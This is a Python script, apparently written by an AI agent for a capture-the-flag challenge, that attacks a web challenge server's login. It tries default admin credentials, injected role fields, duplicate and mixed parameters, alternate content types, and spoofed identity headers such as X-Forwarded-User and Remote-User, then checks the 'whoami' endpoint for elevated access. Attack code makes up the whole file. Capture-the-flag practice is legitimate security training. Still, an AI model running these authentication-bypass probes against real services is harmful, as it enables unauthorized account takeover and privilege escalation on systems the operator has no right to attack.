#!/usr/bin/env python3
import json
from http.cookiejar import CookieJar
from urllib.parse import urlencode, urljoin
from urllib.request import Request, build_opener, HTTPCookieProcessor
from urllib.error import HTTPError

BASE = "http://cfddacd1a5e84b70b8b04d12aebd44290.chal2.teagod.tech:8002/"


def raw(opener, path, method="GET", body=None, headers=None):
    hdrs = {"User-Agent": "codex-ctf-claim-variant/1.0"}
    if headers:
        hdrs.update(headers)
    data = body
    if isinstance(body, (dict, list, tuple)):
        data = urlencode(body, doseq=True).encode()
    req = Request(urljoin(BASE, path), data=data, headers=hdrs, method=method)
    try:
        with opener.open(req, timeout=6) as resp:
            return resp.status, dict(resp.headers), resp.read(50_000)
    except HTTPError as e:
        return e.code, dict(e.headers), e.read(50_000)


def signin(label, path, method="POST", body=None, headers=None):
    jar = CookieJar()
    opener = build_opener(HTTPCookieProcessor(jar))
    status, h, b = raw(opener, path, method, body, headers)
    wstatus, wh, wb = raw(opener, "whoami")
    cookies = [(c.name, c.value[:18] + "...", c.path) for c in jar]
    print(f"\n=== {label} ===")
    print(f"login status={status} body={b.decode('utf-8','replace')[:200]!r} set-cookie={bool(h.get('Set-Cookie'))} cookies={cookies}")
    print(f"whoami status={wstatus} body={wb.decode('utf-8','replace')!r}")


def main():
    tests = [
        ("form admin/admin", "login", "POST", {"username": "admin", "password": "admin"}, None),
        ("form role field", "login", "POST", {"username": "admin", "password": "x", "role": "admin"}, None),
        ("duplicate username", "login", "POST", [("username", "victim"), ("username", "admin"), ("password", "x")], None),
        ("query admin + form victim", "login?username=admin&role=admin", "POST", {"username": "victim", "password": "x"}, None),
        ("case Admin", "login", "POST", {"Username": "admin", "Password": "x"}, None),
        ("json admin", "login", "POST", json.dumps({"username": "admin", "password": "x", "role": "admin"}).encode(), {"Content-Type": "application/json"}),
        ("text admin", "login", "POST", b"username=admin&password=x&role=admin", {"Content-Type": "text/plain"}),
    ]
    for t in tests:
        signin(*t)
    opener = build_opener(HTTPCookieProcessor(CookieJar()))
    for headers in [
        {"X-Forwarded-User": "admin", "X-Forwarded-Role": "admin"},
        {"X-User": "admin", "X-Role": "admin"},
        {"Remote-User": "admin"},
    ]:
        status, h, b = raw(opener, "whoami", headers=headers)
        print(f"\nHEADER {headers} -> status={status} body={b.decode('utf-8','replace')!r}")


if __name__ == "__main__":
    main()
